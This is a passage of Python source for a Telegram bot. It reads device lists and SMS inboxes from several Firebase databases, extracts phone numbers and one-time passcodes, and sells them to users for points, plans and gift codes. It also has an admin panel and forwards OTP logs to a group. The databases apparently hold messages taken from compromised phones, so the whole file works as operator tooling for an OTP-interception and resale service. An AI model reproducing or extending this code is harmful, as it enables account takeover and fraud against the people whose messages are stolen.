                await asyncio.sleep(FB_RETRY_BACKOFF ** attempt)
                continue
            return None, "TIMEOUT", last_err
        except aiohttp.ClientError as e:
            last_err = f"{type(e).__name__}"
            if attempt < retries:
                await asyncio.sleep(FB_RETRY_BACKOFF ** attempt)
                continue
            return None, "CONNECTION_ERROR", last_err
        except Exception as e:
            return None, "OTHER_ERROR", str(e)[:80]
    return None, "OTHER_ERROR", last_err or "retries exhausted"


def _get_device_name(info, cid):
    if not isinstance(info, dict):
        return cid
    for key in ("modelName", "model", "deviceName", "name"):
        v = info.get(key)
        if v and str(v).strip() and str(v) != "-":
            return str(v).strip()
    return cid


def _get_mob_no(info):
    if not isinstance(info, dict):
        return ""
    raw = (info.get("mobNo") or info.get("mob_no") or info.get("mobile")
           or info.get("phoneNumber") or info.get("phone") or "")
    if not raw:
        return ""
    digits = re.sub(r"\D", "", str(raw))
    if len(digits) == 12 and digits.startswith("91"):
        digits = digits[2:]
    elif len(digits) == 11 and digits.startswith("0"):
        digits = digits[1:]
    if len(digits) == 10 and digits[0] in "6789":
        return digits
    return ""


def _newest_messages(msgs, limit=FB_MESSAGES_LIMIT):
    if not isinstance(msgs, dict):
        return []
    try:
        keys = sorted(msgs.keys(), key=lambda x: int(x), reverse=True)
    except (TypeError, ValueError):
        keys = list(msgs.keys())[::-1]
    return [msgs[k] for k in keys[:limit] if isinstance(msgs.get(k), dict)]


def _newest_with_keys(msgs, limit=FB_MESSAGES_LIMIT):
    if isinstance(msgs, list):
        out = []
        for i, value in list(enumerate(msgs))[-limit:][::-1]:
            if isinstance(value, dict):
                out.append((str(i), value))
        return out
    if not isinstance(msgs, dict):
        return []

    def _sort_token(k):
        s = str(k)
        try:
            return (0, int(s), "")
        except (TypeError, ValueError):
            return (1, 0, s)

    keys = sorted(msgs.keys(), key=_sort_token, reverse=True)
    out = []
    for k in keys[:limit]:
        v = msgs.get(k)
        if isinstance(v, dict):
            out.append((str(k), v))
    return out


def _extract_msg_body(m: dict) -> str:
    if not isinstance(m, dict):
        return ""
    for key in ("body", "message", "msg", "text", "content",
                "sms", "smsBody", "messageBody", "SMS", "msgBody"):
        v = m.get(key)
        if v is not None and str(v).strip():
            return str(v).strip()
    return ""


def _extract_msg_sender(m: dict) -> str:
    if not isinstance(m, dict):
        return "Unknown"
    for key in ("sender", "from", "address", "number", "phone",
                "phoneNumber", "mobile", "mobNo", "src", "originator",
                "senderNumber", "fromNumber"):
        v = m.get(key)
        if v is not None and str(v).strip():
            return str(v).strip()
    return "Unknown"


def _format_time(ts_key) -> str:
    if not ts_key:
        return "Unknown"
    try:
        s = str(ts_key).strip()
        if re.fullmatch(r"\d+", s):
            n = int(s)
            if n > 10**12:
                n = n // 1000
            elif n < 10**9:
                return s
            dt = datetime.fromtimestamp(n)
            return dt.strftime("%d-%m-%Y | %I:%M:%S %p")
        return s
    except Exception:
        return str(ts_key)


def _extract_msg_time(m: dict, fallback_key: str = "") -> str:
    if isinstance(m, dict):
        for key in ("time", "timestamp", "date", "receivedTime", "received_at",
                    "sentTime", "dateTime", "createdAt"):
            v = m.get(key)
            if v is not None and str(v).strip():
                return _format_time(v)
    if fallback_key:
        return _format_time(fallback_key)
    return "Unknown"


def _extract_otp(body: str) -> Optional[str]:
    if not body:
        return None
    text = str(body).replace("\u200b", " ").replace("\u00a0", " ")
    patterns = [
        r"\b(?:OTP|code|verification|verify|login|passcode)\D{0,20}(\d{4,8})\b",
        r"\b(\d{4,8})\b(?:\D{0,20})(?:OTP|code|verification|verify|login)\b",
    ]
    for pattern in patterns:
        match = re.search(pattern, text, re.IGNORECASE)
        if match:
            candidate = match.group(1)
            if candidate and candidate.isdigit() and 4 <= len(candidate) <= 8:
                return candidate
    return None


def extract_phone_from_messages(msgs) -> Optional[str]:
    try:
        if not isinstance(msgs, dict):
            return None
        counts = Counter()
        for m in _newest_messages(msgs, limit=15):
            if not isinstance(m, dict):
                continue
            text = _extract_msg_body(m)
            for pat in _PHONE_PATTERNS:
                for num in pat.findall(text):
                    d = re.sub(r"\D", "", num)
                    if len(d) == 10 and d[0] in "6789":
                        counts[d] += 1
                    elif len(d) == 12 and d.startswith("91") and d[2] in "6789":
                        counts[d[2:]] += 1
        return counts.most_common(1)[0][0] if counts else None
    except Exception:
        return None


async def _try_fetch_clients(session, fb_url: str):
    data, status, _ = await fb_get_json(session, build_fb_endpoint(fb_url, ""))
    if status == "SUCCESS" and isinstance(data, dict):
        clients = None
        if isinstance(data.get("clients"), dict):
            clients = data["clients"]
        elif isinstance(data.get("devices"), dict):
            clients = data["devices"]
        messages = data.get("messages") if isinstance(data.get("messages"), dict) else {}
        if isinstance(clients, dict) and clients:
            return clients, messages
    (cdata, cst, _), (ddata, dst, _) = await asyncio.gather(
        fb_get_json(session, build_fb_endpoint(fb_url, "clients"),
                    max_bytes=FB_CLIENTS_MAX_BYTES, retries=0),
        fb_get_json(session, build_fb_endpoint(fb_url, "devices"),
                    max_bytes=FB_CLIENTS_MAX_BYTES, retries=0),
    )
    if cst == "SUCCESS" and isinstance(cdata, dict) and cdata:
        return cdata, {}
    if dst == "SUCCESS" and isinstance(ddata, dict) and ddata:
        return ddata, {}
    return {}, {}


async def _fetch_phone_lookup(session, fb_url: str, cid: str):
    try:
        murl = build_fb_endpoint(fb_url, f"messages/{cid}",
                                 query='orderBy="$key"&limitToLast=15')
        fetched, status, _ = await fb_get_json(
            session, murl, max_bytes=FB_CLIENTS_MAX_BYTES,
            timeout=min(FB_REQUEST_TIMEOUT, 4), retries=0)
        if status == "SUCCESS" and isinstance(fetched, dict):
            return cid, extract_phone_from_messages(fetched)
    except Exception:
        pass
    return cid, None


async def fetch_devices_from_one(fb_url: str, fb_tag: str,
                                 only_online: bool = True,
                                 prefetched=None) -> Dict[str, dict]:
    session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
    result = {}
    try:
        clients, messages_node = prefetched or await _try_fetch_clients(session, fb_url)
        if not clients:
            return {}
        phone_lookups = {}
        lookup_ids = [
            str(cid) for cid, info in clients.items()
            if isinstance(info, dict)
            and (not only_online or info.get("status") is True)
            and not _get_mob_no(info)
            and not isinstance(messages_node.get(cid), dict)
        ][:50]
        if lookup_ids:
            lookup_results = await asyncio.gather(*[
                _fetch_phone_lookup(session, fb_url, cid) for cid in lookup_ids
            ], return_exceptions=True)
            phone_lookups = {
                cid: phone for res in lookup_results
                if isinstance(res, tuple)
                for cid, phone in [res]
                if phone
            }
        for cid, info in clients.items():
            try:
                if not isinstance(info, dict):
                    continue
                is_online = info.get("status") is True
                if only_online and not is_online:
                    continue
                if not only_online and is_online:
                    continue
                phone = _get_mob_no(info)
                if not phone:
                    m_data = messages_node.get(cid) if isinstance(messages_node, dict) else None
                    if not isinstance(m_data, dict):
                        ext = phone_lookups.get(str(cid))
                        if ext:
                            phone = ext
                    if isinstance(m_data, dict) and m_data:
                        ext = extract_phone_from_messages(m_data)
                        if ext:
                            phone = ext
                if not phone:
                    continue
                prefixed_id = f"{fb_tag}|{cid}"
                result[prefixed_id] = {
                    "name": _get_device_name(info, cid),
                    "phone": phone,
                    "raw": info,
                    "online": is_online,
                    "fb_url": fb_url,
                    "fb_tag": fb_tag,
                    "real_cid": cid,
                }
            except Exception:
                continue
        return result
    finally:
        try:
            await session.close()
        except Exception:
            pass


async def fetch_counts_from_one(fb_url: str, fb_tag: str, prefetched=None) -> Tuple[int, int]:
    session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
    online = 0
    offline = 0
    try:
        clients, _ = prefetched or await _try_fetch_clients(session, fb_url)
        if not clients:
            return 0, 0
        for cid, info in clients.items():
            try:
                if not isinstance(info, dict):
                    continue
                if info.get("status") is True:
                    online += 1
                else:
                    offline += 1
            except Exception:
                continue
        return online, offline
    finally:
        try:
            await session.close()
        except Exception:
            pass


async def fetch_counts_all_firebases(fb_list: List[tuple], prefetched=None) -> Tuple[int, int, Dict[str, dict]]:
    prefetched = prefetched or {}
    tasks = [fetch_counts_from_one(url, tag, prefetched=prefetched.get(url))
             for url, tag in fb_list]
    results = await asyncio.gather(*tasks, return_exceptions=True)
    total_online = 0
    total_offline = 0
    per_fb: Dict[str, dict] = {}
    for (url, tag), r in zip(fb_list, results):
        if isinstance(r, Exception) or not r:
            per_fb[tag] = {"online": 0, "offline": 0}
            continue
        per_fb[tag] = {"online": r[0], "offline": r[1]}
        total_online += r[0]
        total_offline += r[1]
    return total_online, total_offline, per_fb


async def fetch_devices_all_firebases(fb_list: List[tuple],
                                       only_online: bool = True,
                                       max_per_fb: int = 100,
                                       prefetched=None) -> Dict[str, dict]:
    prefetched = prefetched or {}
    tasks = [fetch_devices_from_one(url, tag, only_online,
                                     prefetched=prefetched.get(url))
             for url, tag in fb_list]
    results = await asyncio.gather(*tasks, return_exceptions=True)
    merged = {}
    for r in results:
        if isinstance(r, Exception) or not r:
            continue
        for k, v in list(r.items())[:max_per_fb]:
            merged[k] = v
    return merged


async def refresh_global_device_cache():
    global global_device_cache, _last_refresh_time
    if not global_fb_list:
        global_device_cache = {
            "devices": {}, "online_count": 0, "offline_count": 0,
            "per_fb": {},
            "updated_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        }
        _save_global_device_cache(global_device_cache)
        _last_refresh_time = time.monotonic()
        return global_device_cache
    try:
        devices_task = fetch_devices_all_firebases(
            global_fb_list, only_online=True, max_per_fb=150)
        counts_task = fetch_counts_all_firebases(global_fb_list)
        devices, (online_count, offline_count, per_fb) = await asyncio.gather(
            devices_task, counts_task)
        global_device_cache = {
            "devices": devices or {},
            "online_count": len(devices or {}),
            "raw_online_count": online_count,
            "offline_count": offline_count,
            "per_fb": per_fb or {},
            "updated_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        }
        _save_global_device_cache(global_device_cache)
        _last_refresh_time = time.monotonic()
    except Exception as exc:
        logger.error("global device cache refresh failed: %s", exc)
    return global_device_cache


refresh_all_firebase_devices = refresh_global_device_cache


async def _global_device_refresh_loop():
    global _last_refresh_time
    while True:
        try:
            await refresh_global_device_cache()
            _last_refresh_time = time.monotonic()
            await asyncio.sleep(ADMIN_DEVICE_REFRESH_INTERVAL)
        except asyncio.CancelledError:
            raise
        except Exception as exc:
            logger.error("global device refresh loop: %s", exc)
            await asyncio.sleep(ADMIN_DEVICE_REFRESH_INTERVAL)


async def fetch_last_sms(fb_url: str, device_id: str, limit: int = FB_MESSAGES_LIMIT):
    session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
    try:
        url = build_fb_endpoint(fb_url, f"messages/{device_id}",
                                query=f'orderBy="$key"&limitToLast={limit}')
        data, status, _ = await fb_get_json(session, url)
        if status == "SUCCESS" and isinstance(data, (dict, list)):
            return _newest_with_keys(data, limit=limit)
        url = build_fb_endpoint(fb_url, f"messages/{device_id}")
        data, status, _ = await fb_get_json(session, url)
        if status != "SUCCESS" or not isinstance(data, (dict, list)):
            return []
        return _newest_with_keys(data, limit=limit)
    finally:
        try:
            await session.close()
        except Exception:
            pass


# ============================================================
# SESSIONS & MONITORS
# ============================================================
user_sessions: Dict[int, dict] = {}
sms_monitor_tasks: Dict[int, asyncio.Task] = {}
sms_monitor_state: Dict[int, dict] = {}
bot_instance: Optional[Bot] = None


def _parse_prefixed(device_id: str):
    if "|" in device_id:
        parts = device_id.split("|", 1)
        return parts[0], parts[1]
    return "", device_id


def _find_fb_url_by_tag(uid: int, tag: str) -> Optional[str]:
    for url, t in global_fb_list:
        if t == tag:
            return url
    sess = user_sessions.get(uid)
    if sess:
        for url, t in sess.get("fb_list", []):
            if t == tag:
                return url
    return None


# ============================================================
# STYLING & BUTTON HELPERS
# ============================================================
def _emoji_id_for_text(text: str) -> Optional[str]:
    if not PREMIUM_EMOJI_ENABLED:
        return None
    for em, eid in DEFAULT_TG_CUSTOM_EMOJIS.items():
        if em in text:
            return eid
    return None


def styled_button(text: str, callback_data: str, style: str = None,
                  icon_custom_emoji_id: str = None):
    kwargs = {"callback_data": callback_data}
    eid = icon_custom_emoji_id or _emoji_id_for_text(text)
    if style or eid:
        akw = {}
        if style:
            akw["style"] = style
        if eid:
            akw["icon_custom_emoji_id"] = eid
        kwargs["api_kwargs"] = akw
    try:
        return InlineKeyboardButton(text, **kwargs)
    except TypeError:
        return InlineKeyboardButton(text, callback_data=callback_data)


def _url_button(text: str, url: str, style: str = None):
    kwargs = {"url": url}
    eid = _emoji_id_for_text(text)
    if style or eid:
        akw = {}
        if style:
            akw["style"] = style
        if eid:
            akw["icon_custom_emoji_id"] = eid
        kwargs["api_kwargs"] = akw
    try:
        return InlineKeyboardButton(text, **kwargs)
    except TypeError:
        return InlineKeyboardButton(text, url=url)


def main_inline_menu_kb(uid: int = 0) -> InlineKeyboardMarkup:
    """Exact stylized Main Menu buttons with TG Premium emoji IDs."""
    rows = [
        [
            styled_button("📱 𝐆ᴇᴛ 𝐍ᴜᴍʙᴇʀ", "generate_number", "primary"),
            styled_button("🔎 𝐒ᴇᴀʀᴄʜ 𝐍ᴜᴍʙᴇʀ", "menu_search_num", "primary"),
        ],
        [
            styled_button("💎 𝐁ᴜʏ 𝐀ᴄᴄᴇss", "menu_buy_access", "success"),
            styled_button("🎁 𝐆ɪғᴛ 𝐂ᴏᴅᴇ", "menu_gift_code", "success"),
        ],
        [
            styled_button("🏆 𝐋ᴇᴀᴅᴇʀʙᴏᴀʀᴅ", "menu_leaderboard", "primary"),
            styled_button("📊 𝐒ᴛᴀᴛs", "menu_stats", "primary"),
        ],
        [
            styled_button("👥 𝐑ᴇғᴇʀ & 𝐄ᴀʀɴ", "menu_refer", "primary"),
            styled_button("📜 𝐇ɪsᴛᴏʀʏ", "menu_history", "primary"),
        ],
        [
            styled_button("🔐 𝐏ʀɪᴠᴀᴛᴇ 𝐃ʙ", "menu_private_db", "success"),
            _url_button("🔄 𝐔ᴘᴅᴀᴛᴇ", UPDATE_CHANNEL_URL, "primary"),
        ],
    ]
    if uid in ADMIN_IDS:
        rows.append([styled_button("👑 𝐀ᴅᴍɪɴ 𝐂ᴏɴsᴏʟᴇ", "admin_back", "danger")])
    return InlineKeyboardMarkup(rows)


def otp_forward_kb() -> InlineKeyboardMarkup:
    """Button attached to auto-forwarded OTP logs in the group."""
    return InlineKeyboardMarkup([
        [_url_button(BOT_BUTTON_LABEL, BOT_URL, "success")]
    ])


# ============================================================
# SUBMENU HEADERS & QUICK DURATION ROWS
# ============================================================
SUBMENU_HEADERS = {
    "stats": "╭━━━「 📊 𝐁ᴏᴛ 𝐒ᴛᴀᴛɪsᴛɪᴄs 」━━━╮",
    "refer": "╭━━━「 ⚙️ 𝐑ᴇғᴇʀ 𝐒ᴇᴛ 」━━━╮",
    "gift_acc": "╭━━━「 🎁 𝐆ɪғᴛ 𝐀ᴄᴄᴇss 」━━━╮",
    "gift_all": "╭━━━「 🎁  𝐆ɪғᴛ 𝐀ʟʟ 𝐔sᴇʀs━━━╮",
    "gift_codes": "╭━━━「 🎟️ 𝐆ɪғᴛ 𝐂ᴏᴅᴇs 」━━━╮",
    "menu_num": "╭━━━「 📸 𝐌ᴇɴᴜ & 𝐍ᴜᴍʙᴇʀ 」━━━╮",
    "broadcast": "╭━━━「 📢 𝐁ʀᴏᴀᴅᴄᴀsᴛ 」━━━╮",
    "otp_grp": "╭━━━「 📡 𝐎ᴛᴘ 𝐆ʀᴏᴜᴘ 」━━━╮",
    "add_fj": "╭━━━「 ➕ 𝐀ᴅᴅ 𝐅ᴏʀᴄᴇ 𝐉ᴏɪɴ 」━━━╮",
    "list_fj": "╭━━━「 📋 𝐅ᴏʀᴄᴇ 𝐉ᴏɪɴ 」━━━╮",
    "admins": "╭━━━「 👮 𝐌ᴀɴᴀɢᴇ 𝐀ᴅᴍɪɴ 」━━━╮",
    "bal_reset": "╭━━━「 ♻️ 𝐁ᴀʟᴀɴᴄᴇ 𝐑ᴇsᴇᴛ 」━━━╮",
    "add_time": "╭━━━「 ⏳ 𝐀ᴅᴅ 𝐓ɪᴍᴇ 」━━━╮",
    "user_mgr": "╭━━━「 👤 𝐔sᴇʀ 𝐌ᴀɴᴀɢᴇ 」━━━╮",
    "search_u": "╭━━━「 🔎 𝐒ᴇᴀʀᴄʜ 𝐔sᴇʀ 」━━━╮",
    "ban_unban": "╭━━━「 🚫 𝐁ᴀɴ / 𝐔ɴʙᴀɴ 」━━━╮",
    "acc_ctrl": "╭━━━「 🔐 𝐀ᴄᴄᴇss 𝐂ᴏɴᴛʀᴏʟ 」━━━╮",
    "plan_mgr": "╭━━━「 🎫 𝐏ʟᴀɴ 𝐌ᴀɴᴀɢᴇ 」━━━╮",
    "exp_mgr": "╭━━━「 ⌛ 𝐄xᴘɪʀʏ 𝐌ᴀɴᴀɢᴇ 」━━━╮",
    "perms": "╭━━━「 🛡️ 𝐏ᴇʀᴍɪssɪᴏɴs 」━━━╮",
    "captcha": "╭━━━「 🔔 𝐂ᴀᴘᴛᴄʜᴀ 𝐒ᴇᴛᴛɪɴɢs 」━━━╮",
    "plogs": "╭━━━「 📝 𝐏ᴀɴᴇʟ 𝐋ᴏɢs 」━━━╮",
    "bsettings": "╭━━━「 🧰 𝐁ᴏᴛ 𝐒ᴇᴛᴛɪɴɢs 」━━━╮",
    "glogs": "╭━━━「 📡 𝐆ʀᴏᴜᴘ 𝐋ᴏɢs 」━━━╮",
    "restart": "╭━━━「 🔄 𝐁ᴏᴛ 𝐑ᴇsᴛᴀʀᴛ 」━━━╮",
    "maint": "╭━━━「 📴 𝐌ᴀɪɴᴛᴇɴᴀɴᴄᴇ 」━━━╮",
    "main_menu": "╭━━━「 🏠 𝐌ᴀɪɴ 𝐌ᴇɴᴜ 」━━━╮",
    "red_acc": "╭━━━「 🛠️ 𝐌ᴀɴᴀɢᴇ / 𝐑ᴇᴅᴜᴄᴇ 𝐀ᴄᴄᴇss 」━━━╮",
    "all_users": "╭━━━「 👤 𝐀ʟʟ 𝐔sᴇʀs 」━━━╮",
    "ban_u": "╭━━━「 🚫 𝐁ᴀɴ 𝐔sᴇʀ 」━━━╮",
    "unban_u": "╭━━━「 🔓 𝐔ɴʙᴀɴ 𝐔sᴇʀ 」━━━╮",
    "u_plan": "╭━━━「 💎 𝐔sᴇʀ 𝐏ʟᴀɴ 」━━━╮",
    "u_exp": "╭━━━「 🕒 𝐔sᴇʀ 𝐄xᴘɪʀʏ 」━━━╮",
    "u_hist": "╭━━━「 📜 𝐔sᴇʀ 𝐇ɪsᴛᴏʀʏ 」━━━╮",
    "private_db": "╭━━━「 🔥 𝐏ʀɪᴠᴀᴛᴇ 𝐃𝐁 」━━━╮",
}


def _back_btn():
    return [styled_button("🔙 𝐎ᴡɴᴇʀ 𝐏ᴀɴᴇʟ", "admin_back", "danger")]


def _home_btn():
    return [styled_button("🏠 𝐌ᴀɪɴ 𝐌ᴇɴᴜ", "menu_home", "danger")]


def _quick_duration_rows(prefix: str):
    return [
        [styled_button("⏱️ 30 𝐒ᴇᴄ", f"{prefix}:30s", "primary"), styled_button("⏱️ 60 𝐒ᴇᴄ", f"{prefix}:60s", "primary")],
        [styled_button("⏳ 5 𝐌ɪɴ", f"{prefix}:5m", "success"), styled_button("⏳ 15 𝐌ɪɴ", f"{prefix}:15m", "success"), styled_button("⏳ 30 𝐌ɪɴ", f"{prefix}:30m", "success")],
        [styled_button("🕐 1 𝐇ᴏᴜʀ", f"{prefix}:1h", "primary"), styled_button("🕐 6 𝐇ᴏᴜʀs", f"{prefix}:6h", "primary"), styled_button("🕐 12 𝐇ᴏᴜʀs", f"{prefix}:12h", "primary")],
        [styled_button("📅 1 𝐃ᴀʏ", f"{prefix}:1d", "success"), styled_button("📅 7 𝐃ᴀʏs", f"{prefix}:7d", "success"), styled_button("🗓️ 1 𝐌ᴏɴᴛʜ", f"{prefix}:1mo", "success")],
        [styled_button("➖ -1 𝐇ᴏᴜʀ", f"{prefix}:-1h", "danger"), styled_button("🧹 𝐑ᴇsᴇᴛ 𝐀ʟʟ (0𝐌)", f"{prefix}:0", "danger")],
    ]


def _build_owner_panel_text() -> str:
    acc_mode = "🔴 ᴍᴀɪɴᴛᴇɴᴀɴᴄᴇ ᴏɴ" if maintenance_mode else "🟢 ᴘᴏɪɴᴛs / ᴛɪᴍᴇ ᴀᴄᴛɪᴠᴇ"
    fj_stat = f"🟢 ᴏɴ ({len(REQUIRED_CHANNELS)})" if REQUIRED_CHANNELS else "🔴 ᴏғғ (0)"
    cap_stat = "🟢 ᴏɴ" if captcha_enabled else "🔴 ᴏғғ"
    fb_count = len(global_fb_list)
    adm_count = len(ADMIN_IDS)
    users_count = len(known_users)
    active_sends = len(sms_monitor_tasks)
    gift_count = len(GIFT_CODES_DB)
    pending_pdb = len(PRIVATE_DB_DATA.get("pending", {}))
    per_fb = global_device_cache.get("per_fb") or {}
    if per_fb:
        per_fb_block = "\n".join(
            f"  • {tag}: 🟢 {v.get('online', 0)} | 🔴 {v.get('offline', 0)}"
            for tag, v in per_fb.items()
        )
    else:
        per_fb_block = "  • No cached FB stats yet"
    scanner_stat = f"🟢 Active ({global_device_cache.get('updated_at') or 'ready'})"

    return (
        "<blockquote>"
        " 👑 𝗢ᴡɴᴇʀ 𝗣ᴀɴᴇʟ\n\n"
        f"👑 🤖 {html_escape(BOT_NAME)} v4.0-PHOENIX\n"
        f"𝗢ᴡɴᴇʀ: <code>8750956814</code> (@{html_escape(OWNER_USERNAME)})\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"🔥 ғɪʀᴇʙᴀsᴇ ᴅʙs  : <code>{fb_count}</code>\n"
        f"📥 ᴘʀɪᴠᴀᴛᴇ ᴅʙ ʀᴇǫ: <code>{pending_pdb}</code>\n"
        f"🛡 ᴀᴅᴍɪɴs        : <code>{adm_count}</code>\n"
        f"👥 ᴛᴏᴛᴀʟ ᴜsᴇʀs   : <code>{users_count}</code>\n"
        f"📤 ᴛᴏᴛᴀʟ ᴏᴛᴘs    : <code>{TOTAL_OTPS_SENT}</code>\n"
        f"🚀 ᴀᴄᴛɪᴠᴇ sᴇɴᴅs  : <code>{active_sends}</code>\n"
        f"🎟️ ɢɪғᴛ ᴄᴏᴅᴇs   : <code>{gift_count}</code>\n"
        f"🔓 ᴀᴄᴄᴇss ᴍᴏᴅᴇ   : {acc_mode}\n"
        f"📢 ғᴏʀᴄᴇ ᴊᴏɪɴ    : {fj_stat}\n"
        "📡 ɢʀᴏᴜᴘ ʟᴏɢs    : 🟢 ᴏɴ\n"
        f"👥 ʀᴇғᴇʀ ʀᴇᴡᴀʀᴅ : 🟢 +{REFERRAL_MINUTES}M & +{REFERRAL_POINTS} Pts\n"
        f"🔐 ᴄᴀᴘᴛᴄʜᴀ ɢᴜᴀʀᴅ : {cap_stat}\n"
        f"💳 ᴏᴛᴘ ᴄᴏsᴛ      : <code>{FIRST_OTP_COST} ᴘᴛs / ɴᴜᴍ</code>\n"
        "📱 ᴘᴇʀ ғɪʀᴇʙᴀsᴇ  :\n"
        f"{per_fb_block}\n"
        f"🔄 sᴄᴀɴɴᴇʀ       : {scanner_stat}\n"
        "━━━━━━━━━━━━━━━━━━"
        "</blockquote>"
    )


def admin_panel_kb() -> InlineKeyboardMarkup:
    m_stat = "🔴 𝐎ɴ" if maintenance_mode else "🟢 𝐎ғғ"
    p_stat = "🟢 𝐎ɴ" if PREMIUM_EMOJI_ENABLED else "🔴 𝐎ғғ"
    pend = len(PRIVATE_DB_DATA.get("pending", {}))
    return InlineKeyboardMarkup([
        [styled_button("➕ ADD FIREBASE", "fb_add", "success"), styled_button("📋 MANAGE FIREBASES", "fb_manage", "primary")],
        [styled_button(f"📥 PENDING DB ({pend})", "pdb_pending", "primary"), styled_button("🔥 MANAGE PRIVATE DB", "pdb_manage", "success")],
        [styled_button("📊 𝐁ᴏᴛ 𝐒ᴛᴀᴛɪsᴛɪᴄs", "ap:stats", "primary"), styled_button("⚙️ 𝐑ᴇғᴇʀ 𝐒ᴇᴛ", "ap:refer", "primary")],
        [styled_button("🎁 𝐆ɪғᴛ 𝐀ᴄᴄᴇss", "ap:gift_acc", "success"), styled_button("💎 𝐆ɪғᴛ / ±𝐏ᴏɪɴᴛs", "adm_gift_pts", "success")],
        [styled_button("🎟️ 𝐆ɪғᴛ 𝐂ᴏᴅᴇs", "ap:gift_codes", "success"), styled_button("📸 𝐌ᴇɴᴜ & 𝐍ᴜᴍʙᴇʀ", "ap:menu_num", "primary")],
        [styled_button("📢 𝐁ʀᴏᴀᴅᴄᴀsᴛ", "ap:broadcast", "primary"), styled_button("📡 𝐎ᴛᴘ 𝐆ʀᴏᴜᴘ", "ap:otp_grp", "primary")],
        [styled_button("➕ 𝐀ᴅᴅ 𝐅ᴏʀᴄᴇ 𝐉ᴏɪɴ", "ap:add_fj", "success"), styled_button("📋 𝐅ᴏʀᴄᴇ 𝐉ᴏɪɴ", "ap:list_fj", "primary")],
        [styled_button("👮 𝐌ᴀɴᴀɢᴇ 𝐀ᴅᴍɪɴ", "ap:admins", "primary"), styled_button("♻️ 𝐁ᴀʟᴀɴᴄᴇ 𝐑ᴇsᴇᴛ", "ap:bal_reset", "danger")],
        [styled_button("⏳ 𝐀ᴅᴅ 𝐓ɪᴍᴇ", "ap:add_time", "success"), styled_button("👤 𝐔sᴇʀ 𝐌ᴀɴᴀɢᴇ", "ap:user_mgr", "primary")],
        [styled_button("🔎 𝐒ᴇᴀʀᴄʜ 𝐔sᴇʀ", "ap:search_u", "primary"), styled_button("🚫 𝐁ᴀɴ / 𝐔ɴʙᴀɴ", "ap:ban_unban", "danger")],
        [styled_button("🔐 𝐀ᴄᴄᴇss 𝐂ᴏɴᴛʀᴏʟ", "ap:acc_ctrl", "primary"), styled_button("🎫 𝐏ʟᴀɴ 𝐌ᴀɴᴀɢᴇ", "ap:plan_mgr", "primary")],
        [styled_button("⌛ 𝐄xᴘɪʀʏ 𝐌ᴀɴᴀɢᴇ", "ap:exp_mgr", "primary"), styled_button("🛡️ 𝐏ᴇʀᴍɪssɪᴏɴs", "ap:perms", "primary")],
        [styled_button("📝 𝐏ᴀɴᴇʟ 𝐋ᴏɢs", "ap:plogs", "primary"), styled_button("🧰 𝐁ᴏᴛ 𝐒ᴇᴛᴛɪɴɢs", "ap:bsettings", "primary")],
        [styled_button("💳 𝐏ᴀʏᴍᴇɴᴛ 𝐒ʏsᴛᴇᴍ", "adm_payment_sys", "primary"), styled_button(f"📴 𝐌ᴀɪɴᴛᴇɴᴀɴᴄᴇ ({m_stat})", "ap:maint", "danger")],
        [styled_button("🏠 𝐌ᴀɪɴ 𝐌ᴇɴᴜ", "menu_home", "danger")],
        [styled_button(f"✨ 𝐏ʀᴇᴍɪᴜᴍ 𝐄ᴍᴏᴊɪ: {p_stat}", "prem_emoji_toggle", "success" if PREMIUM_EMOJI_ENABLED else "danger")],
    ])


def admin_firebases_kb():
    rows = []
    if not global_fb_list:
        rows.append([styled_button("➕ ADD FIREBASE", "fb_add", "success")])
    else:
        for i, (url, tag) in enumerate(global_fb_list):
            rows.append([styled_button(f"🔥 {tag}", f"admin_fb_info:{i}", "primary")])
            rows.append([
                styled_button("🔄 REFRESH", f"admin_fb_refresh:{i}", "success"),
                styled_button("🗑 DELETE", f"admin_fb_delete:{i}", "danger"),
            ])
        if len(global_fb_list) < MAX_FIREBASES:
            rows.append([styled_button("➕ ADD FIREBASE", "fb_add", "success")])
    rows.append(_back_btn())
    return InlineKeyboardMarkup(rows)


def _build_submenu_kb(sec: str) -> InlineKeyboardMarkup:
    rows = []
    if sec == "stats":
        rows = [
            [styled_button("👥 𝐓ᴏᴛᴀʟ 𝐔sᴇʀs", "sub:stats_users", "primary"), styled_button("🟢 𝐀ᴄᴛɪᴠᴇ 𝐔sᴇʀs", "sub:stats_active", "success")],
            [styled_button("🔴 𝐁ᴀɴɴᴇᴅ 𝐔sᴇʀs", "sub:stats_banned", "danger"), styled_button("💎 𝐓ᴏᴛᴀʟ 𝐏ᴏɪɴᴛs", "sub:stats_pts", "success")],
            [styled_button("⏳ 𝐓ᴏᴛᴀʟ 𝐓ɪᴍᴇ 𝐀ᴄᴄᴇss", "sub:stats_time", "primary"), styled_button("📡 𝐁ᴏᴛ 𝐔ᴘᴛɪᴍᴇ & 𝐒ᴛᴀᴛᴜs", "sub:stats_uptime", "success")],
        ]
    elif sec == "refer":
        rows = [
            [styled_button("👥 𝐑ᴇғᴇʀ 𝐁ᴏɴᴜs 𝐏ᴏɪɴᴛs", "sub:ref_pts", "primary"), styled_button("⏳ 𝐑ᴇғᴇʀ 𝐓ɪᴍᴇ 𝐁ᴏɴᴜs", "sub:ref_time", "success")],
            [styled_button("📊 𝐑ᴇғᴇʀ 𝐒ᴛᴀᴛɪsᴛɪᴄs", "sub:ref_stats", "primary"), styled_button("🔄 𝐑ᴇsᴇᴛ 𝐑ᴇғᴇʀ 𝐒ᴇᴛᴛɪɴɢs", "sub:ref_reset", "danger")],
        ]
    elif sec == "gift_acc":
        rows = [
            [styled_button("🎁 𝐆ɪғᴛ 𝐀ʟʟ 𝐔sᴇʀs", "ap:gift_all", "success"), styled_button("👤 𝐆ɪғᴛ 𝐒ɪɴɢʟᴇ 𝐔sᴇʀ", "ma_single", "primary")],
            [styled_button("💎 𝐆ɪғᴛ / ±𝐏ᴏɪɴᴛs", "adm_gift_pts", "success"), styled_button("📋 𝐆ɪғᴛ 𝐇ɪsᴛᴏʀʏ", "sub:gift_hist", "primary")],
        ]
    elif sec == "gift_all":
        rows = _quick_duration_rows("qall")
    elif sec == "add_time":
